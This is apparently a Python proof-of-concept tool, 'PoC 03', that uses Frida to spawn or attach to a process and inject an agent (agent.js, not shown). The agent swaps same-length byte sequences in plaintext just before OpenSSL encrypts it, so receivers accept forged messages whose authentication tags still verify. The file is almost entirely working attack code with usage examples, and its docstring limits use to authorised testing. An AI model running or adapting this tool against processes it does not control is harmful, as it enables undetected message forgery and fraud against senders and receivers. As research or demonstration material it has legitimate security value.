#!/usr/bin/env python3
"""PoC 03: tampering with plaintext.

Runs a program (or attaches to one) with agent.js loaded, which rewrites
data just before OpenSSL encrypts it. Each --replace OLD=NEW swaps one byte
sequence for another of the same length. The changed message is what gets
encrypted, so a receiver decrypts it, the authentication tag verifies, and
it acts on something the sender never wrote.

    tamper.py --replace 0100=9999 -- PROGRAM [ARGS...]
    tamper.py --replace OLD=NEW -p PID

Use it only on programs you own or are authorised to test.
"""
from __future__ import annotations

import argparse
import sys
import threading
from pathlib import Path

import frida

AGENT = Path(__file__).with_name("agent.js")


def parse_replace(value: str) -> dict:
    if "=" not in value:
        raise argparse.ArgumentTypeError("use OLD=NEW")
    old, new = value.split("=", 1)
    old_bytes, new_bytes = old.encode(), new.encode()
    if len(old_bytes) != len(new_bytes):
        raise argparse.ArgumentTypeError(
            f"OLD and NEW must be the same length ({len(old_bytes)} vs {len(new_bytes)})")
    if not old_bytes:
        raise argparse.ArgumentTypeError("OLD must not be empty")
    return {"find": list(old_bytes), "replace": list(new_bytes)}


def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="Rewrite data before OpenSSL encrypts it.",
        usage="%(prog)s --replace OLD=NEW ... (-p PID | -- PROGRAM [ARGS...])")
    parser.add_argument("-r", "--replace", action="append", type=parse_replace, default=[],
                        metavar="OLD=NEW", help="replace OLD with NEW (same length); may be repeated")
    parser.add_argument("-p", "--pid", type=int, help="attach to a running process instead of starting one")
    parser.add_argument("command", nargs=argparse.REMAINDER, help="program to run, after --")
    args = parser.parse_args()
    if args.command and args.command[0] == "--":
        args.command = args.command[1:]
    if bool(args.pid) == bool(args.command):
        parser.error("give either -p PID or a program to run after --")
    if not args.replace:
        parser.error("give at least one --replace OLD=NEW")
    return args


def main() -> int:
    args = parse_args()
    changes = 0
    finished = threading.Event()

    def on_message(message, _data):
        nonlocal changes
        if message["type"] == "error":
            print(f"agent error: {message.get('description')}", file=sys.stderr)
            if message.get("stack"):
                print(message["stack"], file=sys.stderr)
            return
        payload = message["payload"]
        if payload.get("installed"):
            return
        changes += 1
        print(f"[tamper] {payload['from']} -> {payload['to']} at offset {payload['at']}", file=sys.stderr)

    device = frida.get_local_device()
    pid = args.pid or device.spawn(args.command)
    session = device.attach(pid)
    session.on("detached", lambda *_: finished.set())

    script = session.create_script(AGENT.read_text(encoding="utf-8"))
    script.on("message", on_message)
    script.load()
    script.exports_sync.configure({"rules": args.replace})
    if not args.pid:
        device.resume(pid)

    try:
        finished.wait()
    except KeyboardInterrupt:
        session.detach()

    print(f"[tamper] made {changes} change(s)", file=sys.stderr)
    return 0 if changes else 1


if __name__ == "__main__":
    sys.exit(main())
